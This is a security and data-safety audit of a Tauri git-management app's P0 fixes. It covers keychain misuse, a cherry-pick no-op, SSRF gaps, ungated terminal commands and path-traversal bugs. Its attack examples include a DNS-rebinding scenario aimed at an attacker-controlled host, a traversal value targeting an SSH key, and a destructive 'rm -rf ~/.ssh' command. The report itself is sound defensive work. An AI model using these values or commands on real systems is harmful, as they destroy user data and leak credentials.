# P0 Independent Audit — Git Switcher

**Auditor:** independent, adversarial. **Date:** 2026-12-08.
**Scope:** the 17 P0 findings (GIT-1..6, SEC-1..6, OPS-1/2, TERM-1/2/3) and the global acceptance criteria of `P0_FINAL_IMPLEMENTATION_PLAN.md` §12.
**Method:** full source inspection of the working tree, vendored-dependency source reading (git2 0.18.3, libgit2-sys 0.16.2+1.7.2, reqwest 0.12.28, hyper-util 0.1.20, url 2.5.8, keyring 3.6.3, portable-pty 0.8.1, sysinfo 0.40.5, tauri-plugin-shell 2.3.5, tauri-plugin-fs 2.5.1), empirical `git` 2.47.0 and libgit2 probe experiments in `/tmp`, and full test-suite execution.

**Constraints honoured:** no production file was modified; no new dependency was introduced; no `git reset`/`stash`/`checkout`/`discard` was performed; no cargo build was run against the shared `src-tauri/target` by any sub-audit (isolated `CARGO_TARGET_DIR`s under `/tmp` were used).

**Classification vocabulary used (only these four):** `VERIFIED_FIXED`, `PARTIALLY_FIXED`, `NOT_FIXED`, `NOT_VERIFIABLE`.

---

## 1. Repository baseline and diff integrity

| Item | Value |
|---|---|
| Repository | `/Users/spire/git-switcher` |
| Branch | `main` |
| HEAD | `a1c1ebb` — *"feat: live git refresh, task manager, and a macOS-native workspace UI"* |
| Merge-base with `origin/main` | `a1c1ebb5e5e57890f273075fb98ed152aa14271d` (= HEAD; nothing pushed) |
| Staged changes | 0 |
| Working tree | **NOT clean** — 28 modified tracked files |
| `git diff --stat HEAD` | `28 files changed, 1484 insertions(+), 295 deletions(-)` |

### 1.1 Untracked files

`.revalidation/` (`git-findings.md`, `ops-term-infra.md`, `sec-findings.md`), `P0_ACCEPTANCE_MATRIX.md`, `P0_DESIGN_REVIEW.md`, `P0_FINAL_IMPLEMENTATION_PLAN.md`, `P0_FIX_DESIGN.md`, `P0_IMPLEMENTATION_REPORT.md`, `P0_REVALIDATION_REPORT.md`, `src-tauri/src/commands/op_manager.rs` (98 L), `src-tauri/src/services/credential_store.rs` (266 L), `src-tauri/src/services/op_manager.rs` (688 L).

### 1.2 Diff numstat (tracked, modified)

| File | + | − |
|---|---|---|
| `src-tauri/src/services/git_service.rs` | 532 | 31 |
| `src-tauri/src/commands/git.rs` | 257 | 209 |
| `src-tauri/src/services/llm_service.rs` | 161 | 0 |
| `src-tauri/src/commands/terminal.rs` | 141 | 12 |
| `src-tauri/src/commands/settings.rs` | 72 | 4 |
| `src-tauri/src/commands/credentials.rs` | 63 | 11 |
| `src-tauri/src/db/schema.rs` | 43 | 6 |
| `src-tauri/src/models/settings.rs` | 43 | 2 |
| `src-tauri/src/error.rs` | 36 | 0 |
| `src-tauri/src/lib.rs` | 26 | 0 |
| `src-tauri/src/commands/events.rs` | 24 | 0 |
| `src-tauri/src/components/LlmSettings.tsx` | 35 | 2 |
| `src-tauri/capabilities/default.json` | 1 | 2 (removed `shell:allow-execute`) |

Plus small edits to `src-tauri/src/{commands/operation_policy.rs, commands/projects.rs, services/git_backend.rs, services/mod.rs, commands/mod.rs}` and frontend `src/{locales/en.json, locales/zh-CN.json, lib/syntaxHighlight.ts, lib/tauri.ts, types.ts, components/DiffViewer.tsx, components/RemoteManager.tsx, components/CredentialsSettings*.tsx, components/LlmSettings.test.tsx}`.

### 1.3 Integrity verdict

- **No new dependencies.** `src-tauri/Cargo.toml`, `src-tauri/Cargo.lock`, `package.json`, `package-lock.json`, `src-tauri/tauri.conf.json` are all **unchanged**. The implementation report's claim is accurate.
- **No unrelated changes.** All 28 modified files are accounted for by the file list in `P0_IMPLEMENTATION_REPORT.md` §4 (`P0_IMPLEMENTATION_REPORT.md:150-154`), verified by basename match against the brace-expanded list.
- **No production code was modified by this audit.** `git status` after the audit is byte-identical to the baseline above.

---

## 2. Executive verdict

> ## **NOT SAFE TO MERGE.**
>
> The P0 implementation is **substantially better than the pre-P0 baseline** and contains genuinely well-engineered components — the `OpManager` confirmation gate, the `catch_unwind` boundary, the `RepoLocks` timeout ownership transfer, the SSRF IP classifier, the `escapeHtml`-first diff rendering, and the `checkout_commit` `.safe()` semantics are all real and correct.
>
> **But the acceptance matrix is materially wrong.** It claims ✅13 / 🟡4 / ❌0. Independent verification supports **✅3 / 🟡12 / ❌2**. Two findings the report marks fully fixed are, in effect, not fixed at all, and one of them actively destroys user data on upgrade.

### 2.1 The five defects that decide the merge verdict

1. **CRITICAL — the OS keychain is never used, and the LLM API key is destroyed on first launch.**
   `src-tauri/Cargo.toml:41` declares `keyring = "3"` with **no `features`**. `src-tauri/Cargo.lock:2372-2379` resolves keyring 3.6.3 with dependencies `["log", "zeroize"]` — `security-framework` is **absent**. keyring 3.6.3 has *no default features*; without `apple-native` it falls back to the platform-independent **mock** store (`keyring-3.6.3/src/lib.rs:70-73`, `:279-280`), whose state is **per-`Entry` and dropped with the `Entry`** (`keyring-3.6.3/src/mock.rs:205-233`).
   Consequences, all verified in source:
   - `credential_store.rs:61-77` `is_available()` probes a throwaway mock entry → returns `true` (false positive).
   - `credential_store.rs:39-48` `get_secret()` builds a **fresh** `Entry` → mock returns `NoEntry` → `Ok(None)`.
   - `credential_store.rs:101-120` `migrate_credentials`: `set_secret` succeeds, the read-back on a *different* `Entry` returns `None`, verification **always fails** → **no git credential is ever migrated**; plaintext stays in a world-readable SQLite DB forever, and a warning is logged on every launch.
   - `commands/credentials.rs:48-57` `upsert_git_credential`: `is_available()`=true, `set_secret`=Ok, `get_secret`=None → returns `Err("Failed to verify credential in the OS Keychain; nothing was saved")` → **saving a git credential is impossible.**
   - `commands/settings.rs:100-127` `migrate_llm_key` reuses the **same** `Entry` for write and read-back → the mock trivially satisfies the comparison → `api_key = ""` + `key_in_keychain = true` are persisted → the mock credential is dropped at function return → **the user's LLM API key is irreversibly destroyed.** `commands/settings.rs:216-229` `set_llm_api_key` does the same, with **no read-back verification at all**.
   - `commands/settings.rs:82-94` `get_llm_config_with_key` (fresh `Entry`) → `NoEntry` → `api_key = ""` → every LLM call is unauthenticated.
   - Because no row ever reaches `secret_store == "keychain"`, `git_service.rs:1298-1305` always takes the `GIT_CREDS_SECRET_FILE` degraded branch — **the plaintext-on-disk temp-file path is the normal operating mode, not an edge case.**

2. **CRITICAL — `cherry_pick` / `cherry_pick_range` never apply anything, and report success.**
   `git_service.rs:1832` and `:1960` call `repo.cherrypick_commit(&commit, &head_commit, 0, None)` and **discard the returned `Index`** (`.map_err(...)?;`). Verified against the vendored sources: `git2-0.18.3/src/repo.rs:3020-3039` returns `Result<Index, Error>`, and `libgit2 cherrypick.c:117-166` `git_cherrypick_commit` writes **only** into that out-index via `git_merge_trees(out, ...)` — no checkout, no repository-index write, no `CHERRY_PICK_HEAD`, no state (contrast `git_cherrypick` at `cherrypick.c:168-219`).
   The code then re-reads `repo.index()` (`:1836`, `:1964`) — the **unmodified** repository index. Therefore:
   - `index.has_conflicts()` is **always false** → the conflict branch (`:1839-1846`, `:1967-1979`) is **dead code**.
   - `index.write_tree()` returns **HEAD's tree** → the commit at `:1866`/`:2005` is an **empty commit**, and `success: true` is returned.
   - No `CHERRY_PICK_HEAD` is ever written, so `git_cherry_pick_continue` (`git.rs:1713` → `git_service.rs:3222`, `["cherry-pick","--continue"]`) and `git_abort_cherry_pick` (`git.rs:1699` → `git_service.rs:3207`, `["cherry-pick","--abort"]`) both fail with `error: no cherry-pick or revert in progress` (empirically reproduced).
   - `repo.state()` stays `Clean`, so `ensure_clean_state` cannot detect a conflicted cherry-pick.
   This is a **silent no-op with a false success message** plus a bogus empty commit on the user's branch.

3. **CRITICAL — a fast-forward merge silently overwrites untracked user files.**
   `git_service.rs:1544` `repo.checkout_head(Some(&mut CheckoutBuilder::new().force()))`, guarded only by `ensure_worktree_clean` (`:3627-3631`) which sets `include_untracked(false)` and carries the **false** comment *"Untracked files are ignored (they are not overwritten by these ops)"*. Empirically reproduced: an untracked `new.txt` containing user data is replaced by the branch version and `success: true` is returned. Real `git merge --ff-only` refuses with `error: The following untracked working tree files would be overwritten by merge`.

4. **HIGH — `delete_branch` deletes unmerged branches without `force` when HEAD is unborn/orphan.**
   `git_service.rs:1471-1484`: `let head_oid = repo.head().ok().and_then(|h| h.target());` then `match (head_oid, branch.get().target()) { (Some(head), Some(tip)) => …, _ => true }` with the comment *"No HEAD target or no tip: nothing can be lost by deleting."* On an unborn/orphan HEAD, `repo.head()` errors → `head_oid = None` → the tuple is `(None, Some(tip))` → falls to `_ => true` → `branch.delete()` succeeds. Empirically reproduced: `main` with real commits is deleted; `git fsck --lost-found` reports `dangling commit 434dc3a…`. Real git refuses: `error: the branch 'main' is not fully merged`.

5. **HIGH — SEC-4 has no DNS pinning and no proxy isolation.** DNS rebinding and an inherited `HTTP_PROXY` both bypass the private-address blocklist. Per the audit brief, **SEC-4 is reported as NOT FULLY VERIFIED.**

### 2.2 Additional structural problem: the authorization model is bypassable by design

`terminal_open` (`terminal.rs:914-925`, registered `lib.rs:559`) spawns a PTY shell in a **renderer-supplied `cwd`** and types a renderer-supplied `command` into it; `terminal_write` (`terminal.rs:987-994`, registered `lib.rs:565`) writes **arbitrary bytes** to that PTY. Neither is gated. A compromised renderer therefore has arbitrary shell execution with no confirmation, which moots every gate in the application. Independently, only **10 of ~57 mutating commands** route through `OpManager::run`; twelve destructive commands (including `git_discard_file`, `git_delete_remote_branch`, `git_apply_patch`, all history rewrites, and the three batch push/sync commands) have no backend gate at all.

### 2.3 Tally

| Classification | Count | Findings |
|---|---|---|
| `VERIFIED_FIXED` | **3** | GIT-3, SEC-3, SEC-6 |
| `PARTIALLY_FIXED` | **12** | GIT-1, GIT-2, GIT-4, GIT-5, GIT-6, SEC-1, SEC-4, SEC-5, OPS-1, TERM-1, TERM-2, TERM-3 |
| `NOT_FIXED` | **2** | SEC-2, OPS-2 |
| `NOT_VERIFIABLE` | **0** | — |

Report claimed ✅13 / 🟡4 / ❌0. **Audit: ✅3 / 🟡12 / ❌2.**

---

## 3. Detailed findings by security area

### 3.A SSRF (SEC-4) — `PARTIALLY_FIXED` / **NOT FULLY VERIFIED**

**Validated and correct:**

| Control | Evidence |
|---|---|
| URL parse + scheme allow-list | `llm_service.rs:689-697` |
| v4/v6 blocklist incl. IPv4-mapped IPv6, ULA, link-local, CGNAT, `0.0.0.0/8` | `llm_service.rs:637-669` (`v6.to_ipv4_mapped()` recursion at `:663-666`) |
| Redirects disabled on the **single** shared client | `llm_service.rs:738` `redirect(reqwest::redirect::Policy::none())`; every request path uses it (`:555`, `:751`, `:899`) |
| `allow_local_network` defaults to `false`, fail-safe on a missing field | `models/settings.rs:48-49` (`#[serde(default)]`), `:63` |
| TLS/SNI intact — the URL host is never rewritten to an IP | `build_chat_url:841-852`, `build_models_url:586-601` only append a path |
| Every LLM network path is validated | 11 paths enumerated; no other `reqwest::Client` in app code |
| No other network egress exists | no `tauri-plugin-http`, no updater; CSP `connect-src 'self' ipc: http://ipc.localhost` |

**Missing — the two controls the approved design mandated (`P0_DESIGN_REVIEW.md:123`, `:271-277`; `P0_FINAL_IMPLEMENTATION_PLAN.md:757`, still unchecked):**

1. **DNS pinning is absent.** `ensure_endpoint_allowed` (`llm_service.rs:686-729`) resolves via `(host.as_str(), port).to_socket_addrs()` (`:710-718`), validates each address with `check_ip` (`:725-727`), then **discards them**. `get_client()` (`:731-746`) builds the client with only `.timeout(120s)` (`:735`) and the redirect policy (`:738`) — no `.resolve()`, no `.resolve_to_addrs()`. reqwest's own `GaiResolver` performs a **second, independent** getaddrinfo at connection time.
   **Attack:** endpoint `https://rebind.attacker.tld/v1` with TTL 0 alternating `203.0.113.10` (public, passes validation) → `127.0.0.1` / `169.254.169.254` (used by the connection). The `Authorization: Bearer <real API key>` header (`:765-772`, `:558-560`, `:920`) plus the diff/prompt body is delivered to the internal host; the response body is echoed into the UI via the error path (`:774-781`).
2. **`.no_proxy()` is absent.** reqwest 0.12.28 defaults `auto_sys_proxy: true` (`reqwest-0.12.28/src/async_impl/client.rs:309`) and `build()` unconditionally pushes a system proxy matcher (`:419-420`); `hyper-util-0.1.20/src/client/proxy/matcher.rs:228-249` calls `from_env()` reading `ALL_PROXY`/`HTTP_PROXY`/`HTTPS_PROXY`/`NO_PROXY`. Any inherited proxy env var (launch shell, `direnv`, CI wrapper) routes the request through an attacker proxy, which (a) resolves the hostname itself, **bypassing the IP blocklist entirely**, and (b) receives the absolute URI plus the Bearer key in cleartext for `http://` endpoints.

**Residual gaps in the classifier** (none matched by `llm_service.rs:639-652` / `:655-661`): IPv4 `240.0.0.0/4`, `192.0.0.0/24`, `198.18.0.0/15`, `192.88.99.0/24`; IPv6 NAT64 `64:ff9b::/96`, 6to4 `2002::/16`, Teredo `2001::/32`, IPv4-compatible `::a.b.c.d` (`to_ipv4_mapped()` covers only `::ffff:0:0/96`), site-local `fec0::/10`.

**Other residuals:** `http://` to public hosts is permitted (key in cleartext); `import_all_settings` (`projects.rs:787-793`) applies `data.settings` wholesale, so a crafted export file can set `allow_local_network: true` and repoint `endpoint` with no confirmation; `update_settings`/`update_settings_partial` (`settings.rs:161-200`) merge arbitrary renderer settings, so any XSS can flip the opt-in silently; `list_llm_models` (`ai_review.rs:117-124`) falls back to the **stored keychain key** with a **renderer-supplied endpoint**, giving a compromised renderer a one-call key-exfiltration primitive to any public host; `call_llm_api_streaming` (`:892-967`) has no validation of its own (no defence in depth); `(host, port).to_socket_addrs()` is a blocking getaddrinfo inside `async fn`s with no timeout.

**Tests:** `llm_service.rs:1160-1216` contains exactly 3 tests, all calling `is_blocked_ip` or `ensure_endpoint_allowed` with **literal IPs only** — the `to_socket_addrs()` branch is never executed. No test covers a hostname/DNS path, IPv4-mapped IPv6, a connection path, redirect blocking, DNS pinning, or proxies. Per the brief's instruction, a happy-path classifier test does not satisfy this requirement.

### 3.B Credential storage (SEC-1 / SEC-2 / SEC-3)

#### SEC-1 — Git credentials — `PARTIALLY_FIXED`

Genuinely implemented and verified: the IPC DTO redaction (`GitCredentialView`, `models/settings.rs:574-583`, no `secret` field); the removal of the raw `GIT_CREDS_SECRET` env var (repo-wide grep finds it only in two *negative* test assertions); the askpass-by-id design (`git_service.rs:1228`, `:1281-1309`) — the secret is never in argv or env; the write→verify→clear **ordering** (`credential_store.rs:101-111`); and log hygiene (every `log::warn!/info!` in the credential path interpolates only ids, error strings and counts; `error.rs:3-49`, `:194-208` emit only `type`/`message`/`code`).

But the storage itself **never happens** (see §2.1 item 1), and:

| # | Sev | Finding | Evidence |
|---|---|---|---|
| 1 | CRITICAL | keyring compiled with no platform store → mock; nothing reaches the macOS Keychain | `Cargo.toml:41`; `Cargo.lock:2372-2379`; `keyring-3.6.3/src/lib.rs:70-73`, `:279-280`; `mock.rs:205-233` |
| 2 | CRITICAL | `migrate_credentials` can never migrate; plaintext stays in SQLite forever | `credential_store.rs:39-48` (fresh `Entry` per call) vs `:101-120` |
| 3 | HIGH | Saving a git credential is impossible | `commands/credentials.rs:48-57` |
| 4 | HIGH | Temp secret files are **never deleted**; `file.keep()` persists them; the doc comment at `git_service.rs:1252` ("cleaned up at process exit") is false | `git_service.rs:1250-1278`, esp. `:1275` |
| 5 | HIGH | The secret-file cache returns the **stale** path before writing, so a rotated token keeps authenticating with the old one; `delete_git_credential` neither invalidates the cache nor deletes the file | `git_service.rs:1259-1261`; `commands/credentials.rs:82-101` |
| 6 | MEDIUM | Degraded mode silently claims success | `commands/credentials.rs:58-64` returns `Ok(())`; `lib.rs:45-60` log-only; `settings.rs:112` returns `Ok(())` |
| 7 | MEDIUM | World-readable DB and settings file — no `chmod`, no umask hardening | `db/schema.rs:30-57`; observed `0644` files in a `0755` dir under `umask 0022` |
| 8 | LOW | `GitCredential` derives `Serialize` with a live `pub secret: String` and no `#[serde(skip)]`; one future command returning it re-opens the IPC leak, and no test guards it | `models/settings.rs:548-566` |
| 9 | LOW | `delete_git_credential` orphans the keychain entry and deletes the row anyway on delete failure | `commands/credentials.rs:88-94` |

**Migration ordering defects beyond the mock store:** the `?` at `credential_store.rs:111` aborts the whole loop after a successful keychain write, leaving remaining rows unmigrated and one row whose DB marker still says `plaintext` (benign duplicate, re-migrated next launch). `set_llm_api_key` (`settings.rs:216-229`) performs **no read-back verification at all** — asymmetric with `migrate_llm_key`.

**Tests do not exercise the real behaviour.** All 4 tests in `credential_store.rs:125-265` use `FakeBackend`, an in-memory `HashMap` (`:132-172`); `KeychainBackend` — the only code that runs in production — is **never executed**. `askpass_script_resolves_keychain_not_env_secret` (`git_service.rs:5152-5163`) only greps the script text; its negative assertion is **vacuous** (`!text.contains("GIT_CREDS_SECRET\"")` passes while the script *does* reference `"$GIT_CREDS_SECRET_FILE"`). `git_cmd_passes_credential_id_never_secret` (`:5168-5218`) inspects `cmd.get_envs()` for a **keychain-backed** credential only — the degraded `GIT_CREDS_SECRET_FILE` branch, the `0600` mode, the stale cache and file cleanup are untested; no test asserts file permissions.

#### SEC-2 — LLM API key — `NOT_FIXED`

| Defect | Evidence |
|---|---|
| The key is **destroyed** by both write paths | `settings.rs:114-121` (`migrate_llm_key`, same-`Entry` "verification") and `:216-229` (`set_llm_api_key`, no verification) |
| Raw key returned over IPC | `commands/settings.rs:156-159` `get_settings` → `store.get_all()` → full `AppSettings` incl. `llm.api_key` (`models/settings.rs:30`) |
| Raw key accepted **and echoed** over IPC | `settings.rs:161-175` `update_settings` returns `new_settings` verbatim; `:177-200` `update_settings_partial` merges an arbitrary JSON patch |
| Key persisted as plaintext whenever `key_in_keychain == false` | `settings.rs:140-153` `save()` writes `settings.json` (`0644`) |
| Last 4 characters disclosed to the webview | `settings.rs:239-267` `mask_secret` |
| Frontend holds the raw key in React state, populated from `getSettings()`, revealable as `type="text"` | `src/components/LlmSettings.tsx:36`, `:47-59`, `:211` |
| Frontend silently persists the key as plaintext on any `setLlmApiKey` throw, with no user-visible warning | `LlmSettings.tsx:114-119` |

#### SEC-3 — Settings export/import — `VERIFIED_FIXED`

`ExportData` (`projects.rs:731-738`) omits `git_credentials` entirely; `export_all_settings` (`:755-759`) clears `llm.api_key` and sets `key_in_keychain = false` before serializing; `import_all_settings` (`:791-793`) strips an injected `api_key` and forces `key_in_keychain = false`. **No secret reaches the export file.** This is verified.

Non-leak defects that remain and are *not* SEC-3 violations but are worth fixing: the export file is written with `std::fs::write` at a frontend-chosen path with default `0644` (`:771`) and discloses project paths; import forces `key_in_keychain = false`, orphaning this machine's already-stored key so `get_llm_config_with_key` returns an empty key while `get_llm_api_key` still reports `has_key: true`; and import applies `data.settings` wholesale, so an imported file **can** set `llm.allow_local_network = true` and repoint `llm.endpoint` with no confirmation (see §3.A).

### 3.C Backend destructive-operation authorization (GIT-1) — `PARTIALLY_FIXED`

**The mechanism is genuinely backend-enforced and correct for what it covers.** `run_op` (`git.rs:29-51`) is the **only** caller of `OpManager::run` in the tree, and it hard-codes `ticket: None` (`git.rs:45`), so `OpManager::run` (`services/op_manager.rs:441-470`) always takes the `None` arm and shows a Rust-driven `tauri_plugin_dialog` message box via `show_native_confirm`, awaited over a oneshot channel. **The renderer cannot suppress it, cannot pre-approve it, and cannot supply a ticket** (no command accepts one). `authorize_operation` (`commands/op_manager.rs:63-92`) shows the native dialog *before* minting a nonce, so it is not headlessly mintable. Tickets are single-use (`map.remove(ticket)` consumes on any attempt, `op_manager.rs:377-397`), expire after `TICKET_TTL = 120s` with an opportunistic sweep (`:364`), and are bound to op + `std::fs::canonicalize`d repo + `hash_targets(targets)` (order-independent, `:265-274`).

**Coverage is ~18 %.** Only **10 of ~57** mutating commands route through `OpManager::run`:

| Routed (10) | `git.rs` | Kind | Targets |
|---|---|---|---|
| `delete_branch` | 421–441 | `DeleteBranch` | `[name]` |
| `git_reset` | 952–982 | `Reset` | `[target]` |
| `git_push` | 984–1019 | `ForcePush`/`Push` | `&[]` |
| `git_pull` / `git_fetch` | 1021–1078 | `Pull`/`Fetch` | `&[]` |
| `git_stash_drop` | 1134–1170 | `StashDrop` | `["stash@{i}"]` |
| `git_delete_tag` | 1192–1210 | `DeleteTag` | `[name]` |
| `git_clean_execute` | 1731–1743 | `Clean` | **`&[]` — empty** |
| `git_remove_worktree` | 1888–1926 | `RemoveWorktree` | `[name]` |
| `delete_merged_branches` | 2068–2096 | `DeleteMergedBranches` | `branches` |

**Destructive commands with no backend gate (12):** `git_discard_file` (243–250, deletes untracked files from disk via `git_service.rs:813-831`), `git_apply_patch` (1759–1764, **no confirmation of any kind**), `git_squash_commits` (2100–2109), `git_cherry_pick` (497–547), `git_cherry_pick_range` (549–596), `git_rebase` (598–648), `git_reword_commit` (650–688), `git_drop_commit` (690–726), `git_revert_commit` (773–819), `git_amend_commit` (821–837), `git_delete_remote_branch` (931–950, **no confirmation of any kind**), and the three batch commands `push_all` (1417–1437), `push_ahead` (1516–1537), `sync_all` (1599–1619) — each of which mutates **every** registered project. `execute_task_workspace_plan` (`task_workspaces.rs:447-657`) has no `ops: State<OpManager>` parameter at all and mutates N repos via `switch_branch`/`create_branch`/`add_worktree_at`.

In every one of these cases the corresponding `OpKind` variant and `operation_policy` entry **already exist and are never consulted** — the policy layer documents an intent the command layer does not implement.

**Filesystem-mutating commands with no repo validation and no gate:**

| Command | `git.rs` | Defect |
|---|---|---|
| `toggle_hook` | 2483–2501 | `hooks_dir.join(&name)` with **unsanitized** `name` → `name = "../../../../Users/x/.ssh/id_rsa"` escapes the hooks dir → **arbitrary file rename** to `<file>.sample`. Confirmed by reading the source. |
| `create_archive` | 2393–2431 | `output_path` is passed straight to `git archive --output`; only `format` is validated → **arbitrary file overwrite**. Confirmed. |
| `save_gitignore` | 2216–2221 | `std::fs::write(Path::new(&path).join(".gitignore"), content)` — no `validate_repo_path` → writes `.gitignore` into **any** directory. Confirmed. |
| `export_all_settings` | `projects.rs:749-771` | `std::fs::write` at an arbitrary path |
| `read_file_text` | `projects.rs:856-860` | unscoped arbitrary file **read** (exfiltration primitive), registered `lib.rs:372` — bypasses the fs ACL entirely |

**Arbitrary code execution (defeats the whole threat model):** `terminal_open` (`terminal.rs:914-925`, registered `lib.rs:559`) spawns a PTY shell in a renderer-supplied `cwd` and types a renderer-supplied `command` into it; `terminal_write` (`terminal.rs:987-994`, registered `lib.rs:565`) writes arbitrary bytes to that PTY. A renderer that can call any registered command can run `git reset --hard HEAD~5 && rm -rf ~/.ssh` with zero confirmation. **Every gate in §3.C is bypassable by simply not using the gated command.**

**Frontend-only confirmations still guarding destructive ops (8):** `git_discard_file` (`GitOpsPanel.tsx:1129-1140`), `push_all`/`push_ahead`/`sync_all` (`App.tsx:159-161`, `:1185`), `git_cherry_pick`/`_range` (`CommitLog.tsx:414/424`), `git_rebase`/`reword`/`drop`/`revert` (`GitLogViewer.tsx:595/604/616/628`), `git_squash_commits`/`git_amend_commit`. `src/lib/tauri.ts:97-107 trackDestructiveOp` is **not** a gate — it only snapshots HEAD/branch for undo recording.

**Ticket residuals:** targets are renderer-supplied and never verified against the repository, so a compromised renderer can mint a ticket with `targets: []` and the dialog renders **no "Affected:" section** — the user clicks OK blind; `hash_targets` uses `DefaultHasher` (SipHash-1-3), not a cryptographic hash (~2³² collision work); and the entire ticket machinery is **dead code** in production because `run_op` passes `None`.

**Test coverage:** `services/op_manager.rs:575-688` has 7 tests, none of which invokes `OpManager::run` — `run` takes `&AppHandle`, which cannot be constructed in a unit test (`noop_app()` at `:579-581` returns `None` and exists only to silence an unused warning). Untested: panic inside `f`, timeout, cancel-races-completion, terminal-event counting, dialog decline, `list_active_ops` returning a `TimedOut` entry, lock exclusivity against a real `run`, and the 7 routed commands that ignore the cancel token.

### 3.D Operation lifecycle (OPS-1 / OPS-2)

#### OPS-1 — stuck operations after panic — `PARTIALLY_FIXED`

`OpManager::run` is correct: `catch_unwind` is applied **inside** the blocking closure (`op_manager.rs:500`), a panic maps to `AppError::Panic` (`:550`), exactly one terminal event is emitted (`:553-556`), and both the registry entry and the lock are cleaned up (`:559-560`). `run_tracked_op` (`git.rs:730-771`) was correctly fixed to `match` the join result instead of `?`-ing.

But the original bug survives verbatim in `sync_project` (`git.rs:1541-1597`):
```
1548  let op_id = next_op_id();
1550  active_ops.insert(op_id, cancel_flag.clone());      // registered
1551  emit_op_start(&app, op_id, "sync", &path);
1578  .map_err(|e| AppError::Other(format!("Task failed: {}", e)))?;   // panic => return HERE
1580  active_ops.remove(&op_id);                          // never reached
1581  match &result { … emit_op_done / emit_op_error … }   // never reached
```
A panic leaks a `DashMap` entry forever, emits no terminal event, and sticks the spinner. **Sixteen more commands** emit `git-op-start` and then `?`-return on panic: `switch_branch` (115), `git_commit` (284), `git_stash` (333), `git_stash_apply` (374), `merge_branch` (452), `git_cherry_pick` (505), `git_cherry_pick_range` (558), `git_rebase` (606), `git_reword_commit` (659), `git_drop_commit` (698), `git_revert_commit` (781), `git_stash_pop` (1088), `git_add_worktree` (1848), `git_prune_worktrees` (1935), `git_update_submodule` (1986), `git_init_submodules` (2027).

**Timeout path can hold the repo lock permanently.** `op_manager.rs:509-530`: the entry and the `OwnedMutexGuard` are released **only** after `joined.await` (`:520`) in a detached task. If the blocking worker hangs forever (wedged libgit2 call, a `git` child ignoring SIGKILL, a network read on a dead socket), the entry and lock are held for the process lifetime and every subsequent op on that repo returns `Busy` after 5 s — forever. There is no reaper and no `Drop` backstop (`grep` finds no `impl Drop` in `op_manager.rs`). A lost `emit_op_done`/`emit_op_error` is only `log::warn!`ed (`commands/events.rs`), so a failed emit also sticks the spinner permanently.

**`list_active_ops` returns terminal-state entries as live.** On the timeout path `entry.state.store(TimedOut)` happens in the foreground (`:528`) while `registry.remove` happens only in the detached task (`:525`), so `snapshots()` (`:399-411`) reports `state: TimedOut` for an operation that is **still actively mutating the repository**. `ActiveOpsIndicator` renders it as live.

#### OPS-2 — incorrect cancellation — `NOT_FIXED`

| # | Defect | Evidence |
|---|---|---|
| 1 | **7 of 10 routed destructive commands ignore the cancel token** — `move \|_cancel\|` at `git.rs:438` (`delete_branch`), `:966` (`git_reset`), `:1151` (`git_stash_drop`), `:1207` (`git_delete_tag`), `:1739` (`git_clean_execute`), `:1907` (`git_remove_worktree`), `:2083` (`delete_merged_branches`). Cancelling runs the mutation to completion, then `op_manager.rs:536-548` sees `cancel.is_cancelled()` and returns `Err(AppError::Cancelled)`. **The UI says "cancelled" after the working tree has been destroyed.** | as cited |
| 2 | `cancel_git_op` (`git.rs:1623-1636`) **always returns `Ok(())`**, discarding `ops.cancel(id)`'s `bool` — it reports success for unknown, already-finished, and non-cancellable ids | as cited |
| 3 | Legacy `run_with_timeout` (`git_service.rs:1351-1362`) checks the flag **before** `child.try_wait()`, so a cancel racing with completion returns `Ok`; `sync_project` then emits `git-op-done` = **success** | as cited |
| 4 | Cancellation is **mis-classified**: `run_with_timeout` returns `AppError::Other("Operation cancelled")`, which serialises as `{"type":"other","message":"operation cancelled","code":null}` (`error.rs:74-85`, `:194-208`) — the frontend cannot distinguish cancellation from any other failure | as cited |
| 5 | Timeout cannot prevent overlapping operations: the timed-out op keeps the lock, but the ~47 un-routed mutating commands and all 7 batch commands take **no lock at all**, so `push_all` can push a repo while a timed-out `git_reset` is still rewriting HEAD | §3.C |
| 6 | Batch operations use **no** locking policy: `fetch_all` (1346), `git_auto_fetch_all` (1370), `pull_all` (1395), `push_all` (1417), `pull_behind` (1493), `push_ahead` (1516), `sync_all` (1599), `execute_task_workspace_plan` — no lock, no cancellation, no confirmation, no registry; the last emits no lifecycle events at all | as cited |

Only the `Outcome::Done(Ok)` + `is_cancelled()` → `Cancelled` mapping (`op_manager.rs:535-540`) is correct, and it is untested.

### 3.E Git data safety (GIT-2..GIT-6)

#### GIT-2 — merge conflict handling — `PARTIALLY_FIXED`

**The merge conflict path is genuinely fixed and was verified empirically.** `write_merge_state` (`git_service.rs:3649-3653`) writes `repo.path().join("MERGE_HEAD")` and `MERGE_MSG`; `Repository::path()` is the correct per-worktree gitdir (verified on a linked worktree: `git -C <wt> rev-parse --absolute-git-dir` matches, and a real conflicted merge puts `MERGE_HEAD` in the worktree gitdir). `MERGE_MSG` is required (`git commit --no-edit` without it aborts with `Aborting commit due to empty commit message.`) and is written with the correct OID. No hard reset on conflict; `success: false` plus conflicts is returned honestly. `git merge --abort` exits 0 and restores HEAD and worktree; `git commit --no-edit` produces a correct 2-parent merge commit.

Residuals:

| ID | Sev | Finding |
|---|---|---|
| R1 | **CRITICAL** | FF merge force-checkouts over untracked files — `git_service.rs:1544` `CheckoutBuilder::new().force()` + `ensure_worktree_clean` `include_untracked(false)` + the **false** comment at `:3626`. Reproduced: untracked `new.txt` = `"PRECIOUS UNTRACKED USER DATA\n"` → `"FROM BRANCH\n"`, `success: true`. Real git refuses. |
| R2 | **CRITICAL** | `cherry_pick` / `cherry_pick_range` never apply anything and report success (see §2.1 item 2) |
| R5 | HIGH | **The app cannot complete its own conflicted merge.** `commit` (`git_service.rs:968-1008`) builds `parents` from **HEAD only** (`:994`) and never reads `MERGE_HEAD`, so after resolving and staging, the app's `commit` produces a **1-parent commit** (merge parent lost) while `MERGE_HEAD` stays on disk and `repo.state()` stays `Merge` — so every `ensure_clean_state`-guarded mutator refuses. `git_merge_continue` exists in the backend (`git.rs:1705` → `git_service.rs:3216`) but is **never invoked from the frontend** (`grep` over `src/` finds only `git_abort_merge` at `tauri.ts:295` and `git_abort_cherry_pick` at `:299`); `ConflictResolver.tsx` offers only "Abort Merge" (`:210-216`) and "Apply hunks & stage" (`:191`, `:327`). `git merge --abort` in that state is harmless but leaves the linear commit. |
| R6 | MEDIUM | FF merge while HEAD is detached creates a bogus branch literally named `HEAD` (`git_service.rs:1536-1542` uses `head.shorthand()`, which is `"HEAD"` when detached); HEAD stays detached, the worktree is unchanged, and every later git command prints `warning: refname 'HEAD' is ambiguous.` |
